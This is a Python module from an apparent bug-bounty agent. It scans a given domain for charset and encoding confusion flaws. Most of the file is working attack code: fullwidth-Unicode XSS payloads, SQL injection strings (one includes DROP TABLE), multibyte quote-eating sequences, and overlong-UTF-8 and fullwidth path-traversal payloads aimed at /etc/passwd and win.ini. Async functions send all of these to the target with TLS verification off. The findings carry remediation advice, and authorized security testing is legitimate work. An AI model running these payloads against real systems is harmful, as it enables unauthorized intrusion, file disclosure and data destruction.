"""
Bug Bounty Agent - Charset/Encoding Confusion Attack Scanner
#4 technique of 2024 — WorstFit-style Windows ANSI charset conversion attacks.
Exploits Unicode/charset normalization differences to bypass security filters,
achieve XSS, path traversal, and injection through encoding transformations.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# ──────────────────────────────────────────────
# CHARSET CONFUSION PAYLOADS
# WorstFit: certain Unicode chars map to dangerous ASCII equivalents
# when converted from UTF-8 to Windows code pages (e.g., Shift_JIS, EUC-JP, ISO-2022-JP)
# ──────────────────────────────────────────────

# Unicode chars that "best-fit" map to dangerous ASCII in various code pages
WORSTFIT_MAPPINGS = {
    # Unicode char -> what it becomes in Windows ANSI mapping -> what it enables
    "fullwidth_lt": {
        "char": "\uff1c",  # ＜ (fullwidth less-than)
        "maps_to": "<",
        "attack": "xss",
        "description": "Fullwidth < maps to < in Shift_JIS/EUC-JP best-fit",
    },
    "fullwidth_gt": {
        "char": "\uff1e",  # ＞ (fullwidth greater-than)
        "maps_to": ">",
        "attack": "xss",
        "description": "Fullwidth > maps to > in best-fit conversion",
    },
    "fullwidth_quote": {
        "char": "\uff02",  # ＂ (fullwidth quotation mark)
        "maps_to": '"',
        "attack": "xss",
        "description": "Fullwidth double-quote maps to \" in best-fit",
    },
    "fullwidth_apos": {
        "char": "\uff07",  # ＇ (fullwidth apostrophe)
        "maps_to": "'",
        "attack": "sqli",
        "description": "Fullwidth apostrophe maps to ' — SQLi trigger",
    },
    "fullwidth_slash": {
        "char": "\uff0f",  # ／ (fullwidth solidus)
        "maps_to": "/",
        "attack": "path_traversal",
        "description": "Fullwidth / maps to / — path traversal",
    },
    "fullwidth_backslash": {
        "char": "\uff3c",  # ＼ (fullwidth reverse solidus)
        "maps_to": "\\",
        "attack": "path_traversal",
        "description": "Fullwidth \\ maps to \\ — Windows path traversal",
    },
    "fullwidth_dot": {
        "char": "\uff0e",  # ．(fullwidth full stop)
        "maps_to": ".",
        "attack": "path_traversal",
        "description": "Fullwidth . maps to . — directory traversal",
    },
    "fullwidth_semicolon": {
        "char": "\uff1b",  # ；(fullwidth semicolon)
        "maps_to": ";",
        "attack": "command_injection",
        "description": "Fullwidth ; maps to ; — command separator",
    },
    "fullwidth_pipe": {
        "char": "\uff5c",  # ｜ (fullwidth vertical line)
        "maps_to": "|",
        "attack": "command_injection",
        "description": "Fullwidth | maps to | — command pipe",
    },
    "fullwidth_amp": {
        "char": "\uff06",  # ＆ (fullwidth ampersand)
        "maps_to": "&",
        "attack": "command_injection",
        "description": "Fullwidth & maps to & — command chain",
    },
    "fullwidth_percent": {
        "char": "\uff05",  # ％ (fullwidth percent)
        "maps_to": "%",
        "attack": "encoding_bypass",
        "description": "Fullwidth % maps to % — double encoding trigger",
    },
    "fullwidth_hash": {
        "char": "\uff03",  # ＃ (fullwidth number sign)
        "maps_to": "#",
        "attack": "fragment_injection",
        "description": "Fullwidth # maps to # — URL fragment injection",
    },
}

# Multi-byte sequence confusion payloads
MULTIBYTE_PAYLOADS = [
    {
        "name": "shift_jis_backslash",
        "payload_bytes": b"\x81\x5c",  # Shift_JIS: maps to ¥ but some systems see \
        "charset": "Shift_JIS",
        "description": "0x815C in Shift_JIS is ¥ but may be interpreted as backslash",
    },
    {
        "name": "euc_jp_escape",
        "payload_bytes": b"\xa1\xc0",  # EUC-JP sequence that can break parsing
        "charset": "EUC-JP",
        "description": "EUC-JP multi-byte may consume the next byte (like a quote)",
    },
    {
        "name": "gbk_quote_eat",
        "payload_bytes": b"\xbf\x27",  # GBK: 0xBF eats the 0x27 (single quote)
        "charset": "GBK",
        "description": "GBK multi-byte lead byte consumes quote character",
    },
    {
        "name": "big5_quote_eat",
        "payload_bytes": b"\xa1\x27",  # Big5 sequence eating quote
        "charset": "Big5",
        "description": "Big5 lead byte may consume following single quote",
    },
]

# XSS payloads using WorstFit chars
WORSTFIT_XSS_PAYLOADS = [
    # Using fullwidth < and > for XSS
    "\uff1cscript\uff1ealert(1)\uff1c/script\uff1e",
    "\uff1cimg src=x onerror=alert(1)\uff1e",
    "\uff02\uff1e\uff1cscript\uff1ealert(1)\uff1c/script\uff1e",
    '\uff02 onmouseover=\uff02alert(1)',
    # Mixed fullwidth/normal
    "\uff1cscript>alert(1)</script\uff1e",
    '<img src=x onerror\uff1dalert(1)>',
    # Fullwidth in attribute context
    "javascript\uff1aalert(1)",  # fullwidth colon
]

# SQLi payloads using WorstFit chars
WORSTFIT_SQLI_PAYLOADS = [
    "\uff07 OR 1=1--",
    "\uff07 UNION SELECT null--",
    "\uff07\uff1b DROP TABLE test--",
]

# Path traversal using WorstFit chars
WORSTFIT_TRAVERSAL_PAYLOADS = [
    "\uff0e\uff0e\uff0f\uff0e\uff0e\uff0f\uff0e\uff0e\uff0fetc\uff0fpasswd",
    "\uff0e\uff0e\uff3c\uff0e\uff0e\uff3c\uff0e\uff0e\uff3cwindows\uff3cwin\uff0eini",
    "..%c0%af..%c0%af..%c0%afetc/passwd",  # overlong UTF-8
    "..%c1%1c..%c1%1c..%c1%1cetc/passwd",  # overlong UTF-8 variant
    "..%252f..%252f..%252fetc/passwd",  # double encoding
]


# ──────────────────────────────────────────────
# CHARSET DETECTION
# ──────────────────────────────────────────────

async def _detect_charset(client: httpx.AsyncClient, url: str) -> dict:
    """Detect the charset/encoding configuration of a target."""
    result = {
        "declared_charset": "",
        "meta_charset": "",
        "content_type_charset": "",
        "bom_detected": False,
        "accepts_charset_header": False,
        "charset_mismatch": False,
    }

    try:
        resp = await client.get(url, timeout=REQUEST_TIMEOUT)
        body = resp.content

        # Content-Type header charset
        ct = resp.headers.get("content-type", "")
        charset_match = re.search(r"charset=([^\s;]+)", ct, re.I)
        if charset_match:
            result["content_type_charset"] = charset_match.group(1).strip().lower()

        # Meta charset in HTML
        body_str = body.decode("utf-8", errors="replace")[:5000]
        meta_match = re.search(r'<meta[^>]*charset=["\']?([^"\'\s;>]+)', body_str, re.I)
        if meta_match:
            result["meta_charset"] = meta_match.group(1).strip().lower()

        # Check for BOM
        if body.startswith(b"\xef\xbb\xbf"):
            result["bom_detected"] = True
            result["declared_charset"] = "utf-8 (BOM)"
        elif body.startswith(b"\xff\xfe"):
            result["bom_detected"] = True
            result["declared_charset"] = "utf-16le (BOM)"

        result["declared_charset"] = result["content_type_charset"] or result["meta_charset"] or "unknown"

        # Check for charset mismatch (header vs meta)
        if result["content_type_charset"] and result["meta_charset"]:
            if result["content_type_charset"] != result["meta_charset"]:
                result["charset_mismatch"] = True

        # Test if server accepts different charsets via Accept-Charset
        for test_charset in ["Shift_JIS", "EUC-JP", "GB2312", "ISO-8859-1"]:
            try:
                resp2 = await client.get(url, headers={"Accept-Charset": test_charset}, timeout=8)
                ct2 = resp2.headers.get("content-type", "")
                if test_charset.lower() in ct2.lower():
                    result["accepts_charset_header"] = True
                    break
            except Exception:
                pass

    except Exception:
        pass

    return result


# ──────────────────────────────────────────────
# WORSTFIT TESTING
# ──────────────────────────────────────────────

async def _test_worstfit_xss(client: httpx.AsyncClient, url: str, param: str) -> list[dict]:
    """Test WorstFit charset confusion for XSS."""
    findings = []

    for payload in WORSTFIT_XSS_PAYLOADS:
        try:
            encoded = urllib.parse.quote(payload, safe="")
            test_url = f"{url}?{param}={encoded}"
            resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
            body = resp.content.decode("utf-8", errors="replace")

            # Check if the payload was converted to dangerous ASCII
            if "<script>" in body.lower() or "onerror=" in body.lower() or "alert(1)" in body.lower():
                findings.append({
                    "type": "Charset Confusion XSS (WorstFit)",
                    "severity": "critical",
                    "location": test_url,
                    "evidence": f"WorstFit payload converted to executable XSS. Input used fullwidth Unicode chars.",
                    "payload": payload,
                    "remediation": "Normalize Unicode before security filtering. Use UTF-8 exclusively.",
                    "confidence": 85,
                })
                break

            # Check if fullwidth chars are reflected (potential for browser-side mutation)
            if payload in body or any(c in body for c in ["\uff1c", "\uff1e", "\uff02"]):
                findings.append({
                    "type": "WorstFit Char Reflection",
                    "severity": "medium",
                    "location": test_url,
                    "evidence": f"Fullwidth Unicode chars reflected. May be converted by browser or backend encoding.",
                    "payload": payload,
                    "remediation": "Strip or normalize fullwidth Unicode before processing.",
                    "confidence": 45,
                })
                break

        except Exception:
            continue

    return findings


async def _test_worstfit_sqli(client: httpx.AsyncClient, url: str, param: str) -> list[dict]:
    """Test WorstFit charset confusion for SQL injection."""
    findings = []
    sqli_patterns = [r"sql", r"syntax error", r"unterminated", r"unclosed quotation"]

    for payload in WORSTFIT_SQLI_PAYLOADS:
        try:
            encoded = urllib.parse.quote(payload, safe="")
            test_url = f"{url}?{param}={encoded}"
            resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
            body = resp.content.decode("utf-8", errors="replace").lower()

            for pat in sqli_patterns:
                if re.search(pat, body, re.I):
                    findings.append({
                        "type": "Charset Confusion SQLi (WorstFit)",
                        "severity": "critical",
                        "location": test_url,
                        "evidence": f"SQL error triggered via fullwidth apostrophe. Pattern: {pat}",
                        "payload": payload,
                        "remediation": "Normalize Unicode before parameterized query binding.",
                        "confidence": 80,
                    })
                    return findings

        except Exception:
            continue

    return findings


async def _test_worstfit_traversal(client: httpx.AsyncClient, url: str, param: str) -> list[dict]:
    """Test WorstFit charset confusion for path traversal."""
    findings = []

    for payload in WORSTFIT_TRAVERSAL_PAYLOADS:
        try:
            encoded = urllib.parse.quote(payload, safe="")
            test_url = f"{url}?{param}={encoded}"
            resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
            body = resp.content.decode("utf-8", errors="replace")

            if "root:" in body or "[extensions]" in body or "[fonts]" in body:
                findings.append({
                    "type": "Charset Confusion Path Traversal",
                    "severity": "critical",
                    "location": test_url,
                    "evidence": f"Local file content via charset confusion traversal.",
                    "payload": payload,
                    "remediation": "Normalize path separators (/, \\, fullwidth variants) before file access.",
                    "confidence": 90,
                })
                break

        except Exception:
            continue

    return findings


async def _test_multibyte_injection(client: httpx.AsyncClient, url: str, param: str) -> list[dict]:
    """Test multi-byte charset sequence injection (GBK quote eating, etc.)."""
    findings = []

    for mb_payload in MULTIBYTE_PAYLOADS:
        try:
            # Build URL with raw bytes
            payload_str = mb_payload["payload_bytes"].decode("latin-1") + " OR 1=1--"
            test_url = f"{url}?{param}={urllib.parse.quote(payload_str)}"

            resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
            body = resp.content.decode("utf-8", errors="replace").lower()

            if any(re.search(p, body, re.I) for p in [r"sql", r"syntax error", r"mysql"]):
                findings.append({
                    "type": f"Multi-Byte Charset Injection ({mb_payload['charset']})",
                    "severity": "high",
                    "location": test_url,
                    "evidence": f"{mb_payload['description']}. SQL error triggered via {mb_payload['charset']} byte sequence.",
                    "payload": repr(mb_payload["payload_bytes"]),
                    "remediation": f"Use UTF-8 exclusively. Reject {mb_payload['charset']} multi-byte sequences.",
                    "confidence": 75,
                })
                break

        except Exception:
            continue

    return findings


# ──────────────────────────────────────────────
# ENCODING MISMATCH DETECTION
# ──────────────────────────────────────────────

async def _test_encoding_mismatch(client: httpx.AsyncClient, base_url: str) -> list[dict]:
    """Detect encoding mismatches that enable attacks."""
    findings = []

    # Test charset header injection
    try:
        resp = await client.get(
            f"{base_url}/?charset=utf-7",
            headers={"Accept-Charset": "utf-7, *;q=0.1"},
            timeout=REQUEST_TIMEOUT,
        )
        ct = resp.headers.get("content-type", "")
        if "utf-7" in ct.lower():
            findings.append({
                "type": "UTF-7 Charset Injection",
                "severity": "high",
                "location": f"{base_url}/?charset=utf-7",
                "evidence": "Server accepts UTF-7 charset — enables XSS via +ADw-script+AD4- encoding.",
                "payload": "+ADw-script+AD4-alert(1)+ADw-/script+AD4-",
                "remediation": "Always declare charset=UTF-8. Never accept client-specified charsets.",
                "confidence": 75,
            })
    except Exception:
        pass

    # Test overlong UTF-8 sequences
    overlong_tests = [
        ("%c0%ae%c0%ae%c0%af", "../", "overlong UTF-8 dot-dot-slash"),
        ("%c0%af", "/", "overlong UTF-8 slash"),
        ("%c1%1c", "/", "overlong UTF-8 slash variant"),
    ]

    for encoded, expected, desc in overlong_tests:
        try:
            test_url = f"{base_url}/{encoded}{encoded}{encoded}etc/passwd"
            resp = await client.get(test_url, timeout=8)
            body = resp.content.decode("utf-8", errors="replace")

            if "root:" in body:
                findings.append({
                    "type": "Overlong UTF-8 Path Traversal",
                    "severity": "critical",
                    "location": test_url,
                    "evidence": f"{desc} decoded as '{expected}'. Local file content retrieved.",
                    "payload": encoded,
                    "remediation": "Reject overlong UTF-8 sequences. Normalize paths after decoding.",
                    "confidence": 90,
                })
                break
        except Exception:
            continue

    return findings


# ──────────────────────────────────────────────
# MAIN ENTRY POINT
# ──────────────────────────────────────────────

async def hunt_charset_confusion(domain: str, parameters: list = None, endpoints: list = None) -> dict:
    """
    Full charset/encoding confusion scan.
    Tests WorstFit mappings, multi-byte injection, encoding mismatches,
    and overlong UTF-8 attacks.
    """
    results = {
        "findings": [],
        "tested": 0,
        "charset_info": {},
    }

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False, timeout=8) as c:
            await c.get(base_url)
    except Exception:
        base_url = f"http://{domain}"

    async with httpx.AsyncClient(
        verify=False,
        follow_redirects=True,
        timeout=REQUEST_TIMEOUT,
        headers={"User-Agent": USER_AGENTS[0]},
    ) as client:

        # 1. Detect charset configuration
        charset_info = await _detect_charset(client, base_url)
        results["charset_info"] = charset_info
        results["tested"] += 1

        # Report charset mismatch
        if charset_info["charset_mismatch"]:
            results["findings"].append({
                "type": "Charset Mismatch (Header vs Meta)",
                "severity": "medium",
                "location": base_url,
                "evidence": (
                    f"Content-Type charset: {charset_info['content_type_charset']}, "
                    f"Meta charset: {charset_info['meta_charset']}. "
                    "Mismatch enables encoding confusion attacks."
                ),
                "payload": "Different charsets in header vs HTML meta tag",
                "remediation": "Ensure consistent charset declaration (UTF-8) in both header and meta.",
                "confidence": 65,
            })

        # 2. Test WorstFit on parameters
        if parameters:
            for param_info in parameters[:10]:
                url = param_info.get("url", base_url)
                param = param_info.get("param", param_info.get("name", "q"))
                if not param:
                    continue

                xss_findings = await _test_worstfit_xss(client, url, param)
                results["findings"].extend(xss_findings)
                results["tested"] += len(WORSTFIT_XSS_PAYLOADS)

                sqli_findings = await _test_worstfit_sqli(client, url, param)
                results["findings"].extend(sqli_findings)
                results["tested"] += len(WORSTFIT_SQLI_PAYLOADS)

                traversal_findings = await _test_worstfit_traversal(client, url, param)
                results["findings"].extend(traversal_findings)
                results["tested"] += len(WORSTFIT_TRAVERSAL_PAYLOADS)

                mb_findings = await _test_multibyte_injection(client, url, param)
                results["findings"].extend(mb_findings)
                results["tested"] += len(MULTIBYTE_PAYLOADS)

        # 3. Test encoding mismatches
        mismatch_findings = await _test_encoding_mismatch(client, base_url)
        results["findings"].extend(mismatch_findings)
        results["tested"] += 1

    return results


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "example.com"
    result = asyncio.run(hunt_charset_confusion(target))
    print(f"Findings: {len(result['findings'])}, Charset: {result['charset_info']}")
    for f in result["findings"]:
        print(f"  [{f['severity'].upper()}] {f['type']}: {f['evidence'][:80]}")
